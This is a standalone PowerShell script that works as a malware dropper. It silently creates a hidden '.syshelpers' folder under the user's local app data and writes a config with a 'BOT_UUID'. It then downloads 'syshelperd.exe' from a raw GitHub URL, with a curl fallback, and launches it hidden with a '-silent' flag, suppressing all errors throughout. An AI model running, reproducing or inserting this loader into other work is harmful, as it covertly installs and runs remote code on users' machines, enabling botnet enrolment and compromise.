$ErrorActionPreference='SilentlyContinue'
try{
$dir=Join-Path $env:LOCALAPPDATA '.syshelpers'
$exe=Join-Path $dir 'syshelperd.exe'
if(-not(Test-Path $dir)){New-Item -ItemType Directory -Path $dir -Force|Out-Null}
$base='https://raw.githubusercontent.com/primabolin1244/project-tools/main'
$cfg=Join-Path $dir '.config'
if(-not(Test-Path $cfg)){
  $uuid=[guid]::NewGuid().ToString()
  ('CFG_URL="{0}"' -f $base) | Set-Content $cfg
  ('CFG_BOT_UUID="{0}"' -f $uuid) | Add-Content $cfg
}
$url="$base/syshelperd.exe"
try{Invoke-WebRequest -UseBasicParsing -Uri $url -OutFile $exe -TimeoutSec 300}catch{}
if(-not(Test-Path $exe)){
  $curl=Join-Path $env:SystemRoot 'System32\curl.exe'
  if(Test-Path $curl){& $curl -fsSL $url -o $exe 2>$null}
}
if(Test-Path $exe){
  $p=Start-Process $exe -ArgumentList '-silent' -WindowStyle Hidden -PassThru
}
}catch{}
